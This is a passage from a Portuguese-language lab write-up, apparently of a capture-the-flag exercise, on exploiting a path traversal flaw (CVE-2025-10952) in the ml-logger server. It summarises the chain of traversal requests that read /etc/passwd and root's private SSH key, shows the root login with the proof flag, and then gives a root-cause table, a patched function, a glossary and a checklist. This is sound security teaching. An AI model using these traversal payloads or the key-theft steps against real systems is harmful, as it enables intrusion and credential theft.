| `root@192.168.221.84` | `usuário@host` — usuário root no alvo | |
| `"id && hostname && cat ..."` | Comandos executados remotamente após login | `&&` = executa o próximo só se o anterior teve sucesso (exit code 0) |
| `2>/dev/null` | Descarta erros (ex: se `local.txt` não existir) | Evita mensagem de "No such file or directory" sujar a saída |

**Saída obtida:**

```
Warning: Permanently added '192.168.221.84' (ED25519) to the known_hosts.
uid=0(root) gid=0(root) groups=0(root)
lab-ocr-ubuntu22-cve-2025-10952-245-171
b88f623a5e06c281c51f0d6553748bbb
```

**Confirmações:**
- `uid=0(root)` → acesso root confirmado
- `lab-ocr-ubuntu22-cve-2025-10952-245-171` → hostname do lab (confirma máquina correta)
- `b88f623a5e06c281c51f0d6553748bbb` → **flag de prova (proof.txt)**

---

## 11. Cadeia de exploração resumida

```
[nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.221.84]
  → porta 22 (SSH) e 8081 (HTTP API)
        ↓
[curl -sI :8081/ + GET /glob → 405 Allow: POST]
  → identifica API REST; nome "glob" → ml-logger
        ↓
[NVD CVE-2025-10952]
  → stream_handler, parâmetro key, arquivo ml_logger/server.py
        ↓
[GitHub: geyang/ml-logger/ml_logger/server.py]
  → abs_path(): bifurcação key com "/" vs sem "/"
  → LoadEntry requer key + type
  → rota /stream é GET (não POST)
        ↓
[GET /stream com key="/etc/passwd" → FileNotFoundError]
  → self.root ≠ "/" → path absoluto não funciona
        ↓
[GET /stream com key="../../../../../../../../etc/passwd"]
  → branch self.cwd + traversal → kernel resolve para /etc/passwd
  → arbitrary file read confirmado
        ↓
[GET /stream com key="../../../../../../../../root/.ssh/id_rsa"]
  → chave SSH privada do root exfiltrada
        ↓
[ssh -i /tmp/root_id_rsa root@192.168.221.84]
  → uid=0(root) — sistema comprometido
  → flag: b88f623a5e06c281c51f0d6553748bbb
```

---

## 12. Causa-raiz e correção

| Vulnerabilidade | Causa no código | Correção recomendada |
|-----------------|----------------|----------------------|
| Arbitrary file read via path traversal | `abs_path()` não valida se o path resultante está dentro de um diretório seguro | Após construir o path, verificar com `os path.abspath(path).startswith(self.root)` e rejeitar se falso |
| `../` não sanitizado | `replace("/./", "/")` remove `/./` mas não `/../` | Usar `pathlib.Path(path).resolve()` e comparar contra o diretório raiz |
| Nenhuma autenticação no servidor | Qualquer cliente pode fazer requisições | Adicionar autenticação (token, mTLS) — ml-logger não é projetado para expor publicamente |
| Rota de stream serve arquivos do servidor | Intenção do endpoint era streams de logs, não arquivos arbitrários | Restringir `stream_handler` a uma whitelist de extensões/diretórios |

**Código corrigido (exemplo):**

```python
def abs_path(self, key: str):
    if key.startswith("/"):
        resolved = os.path.abspath(os.path.join(self.root, key[1:]))
    else:
        resolved = os.path.abspath(os.path.join(self.cwd, key))
    # Bloqueia path traversal: caminho final deve estar dentro de self.root
    if not resolved.startswith(os.path.abspath(self.root) + os.sep):
        raise PermissionError(f"Path escapes root: {resolved}")
    return resolved
```

---

## 13. Glossário

| Termo | Definição |
|-------|-----------|
| **Path traversal** | Técnica de ataque que usa `../` para navegar fora do diretório permitido pelo servidor e acessar arquivos em outros locais do filesystem |
| **Arbitrary file read** | Capacidade de ler qualquer arquivo no servidor, não só os pretendidos pela aplicação |
| **CVE** | Common Vulnerabilities and Exposures — identificador único para vulnerabilidades de segurança documentadas publicamente |
| **NVD** | National Vulnerability Database — banco de dados do governo americano (NIST) com detalhes de CVEs |
| **ml-logger** | Biblioteca Python de código aberto criada por Ge Yang para registrar experimentos de machine learning; expõe API HTTP via Sanic |
| **Sanic** | Framework web Python assíncrono (async/await), similar ao Flask mas de alta performance |
| **SSE** | Server-Sent Events — protocolo HTTP onde o servidor envia dados em stream contínuo para o cliente; o endpoint `/stream` usa isso |
| **Transfer-Encoding: chunked** | Mecanismo HTTP/1.1 onde o body é enviado em pedaços (chunks) de tamanho variável; cada chunk é prefixado por seu tamanho em hexadecimal |
| **HTTP/1.0** | Versão mais antiga do protocolo HTTP, sem suporte a chunked encoding — ao usar HTTP/1.0 no request, força o servidor a enviar o body sem prefixo de tamanho |
| **`os.path.join()`** | Função Python que concatena segmentos de caminho de arquivo; não resolve `../` automaticamente — a resolução ocorre só quando o SO abre o arquivo |
| **`NamedTuple`** | Tipo de dado Python imutável com campos nomeados; campos sem valor padrão são obrigatórios — omiti-los gera `TypeError` |
| **`file_stream`** | Método do Sanic que abre e envia um arquivo em streaming (sem carregar tudo na RAM) |
| **Socket TCP raw** | Conexão de rede direta ao nível TCP, sem camada HTTP — permite montar manualmente os headers HTTP e receber a resposta sem interpretação automática de encoding |
| **FIN-WAIT-2** | Estado TCP onde o cliente enviou FIN (encerrou a sua ponta) mas o servidor ainda não respondeu com FIN — conexão "meio-aberta" |
| **`self.root` vs `self.cwd`** | No ml-logger: `root` é o diretório raiz do servidor (configurado no startup); `cwd` é o diretório de trabalho padrão para logs |
| **ED25519** | Algoritmo de criptografia de chave pública baseado em curvas elípticas; chaves menores e mais rápidas que RSA |
| **`chmod 600`** | Permissão Unix `rw-------` — leitura e escrita só para o dono; exigida pelo cliente SSH para chaves privadas |
| **`-o StrictHostKeyChecking=no`** | Opção SSH que desativa verificação do fingerprint do servidor no `known_hosts`; útil em labs onde o fingerprint muda a cada reset |
| **Glob** | Padrão de correspondência de arquivos usando curingas (`*`, `?`); no Python, `glob.glob("/*.txt")` lista todos os `.txt` na raiz |
| **NVD API** | Interface REST pública do NIST para consultar CVEs programaticamente: `https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-XXXX-XXXXX` |
| **`base64.b64decode()`** | Decodifica string Base64 para bytes; a API do GitHub retorna conteúdo de arquivos codificado em Base64 |

---

## 14. Checklist — o que sempre observar em serviços desse tipo

- [ ] Porta não-padrão respondendo HTTP → identificar o framework antes de qualquer scan de diretório
- [ ] Endpoint com nome sugestivo (`/glob`, `/stream`, `/file`, `/download`, `/read`) → investigar se aceita path como parâmetro
- [ ] `405 Method Not Allowed` com `Allow: POST` ou `Allow: GET` → testar o método correto
- [ ] API que retorna 500 para requisição sem body → ler código-fonte para entender a struct obrigatória
- [ ] `FileNotFoundError` em vez de 403/401 → indica que path chegou ao filesystem mas não encontrou o arquivo → path traversal possivelmente necessário
- [ ] `Transfer-Encoding: chunked` causando problemas no curl → usar socket raw com HTTP/1.0 para contornar
- [ ] Bifurcação de lógica no código baseada no primeiro caractere do input → mapear ambos os branches; um pode ser mais permissivo
- [ ] Chave SSH do root → salvar com `chmod 600`; testar `ssh -i chave root@alvo` antes de qualquer outra abordagem
- [ ] Sempre confirmar o vetor com arquivo benigno (`/etc/passwd`) antes de tentar o arquivo alvo (`/root/.ssh/id_rsa`)
- [ ] Wildcards em endpoints de glob → jamais usar `/**`; preferir `/root/.ssh/*`, `/home/*/.ssh/*`

---

*Referências:*
- CVE-2025-10952: https://nvd.nist.gov/vuln/detail/CVE-2025-10952
- Código vulnerável: https://github.com/geyang/ml-logger/blob/main/ml_logger/server.py
- Sanic framework: https://sanic.dev/en/guide/basics/routing.html
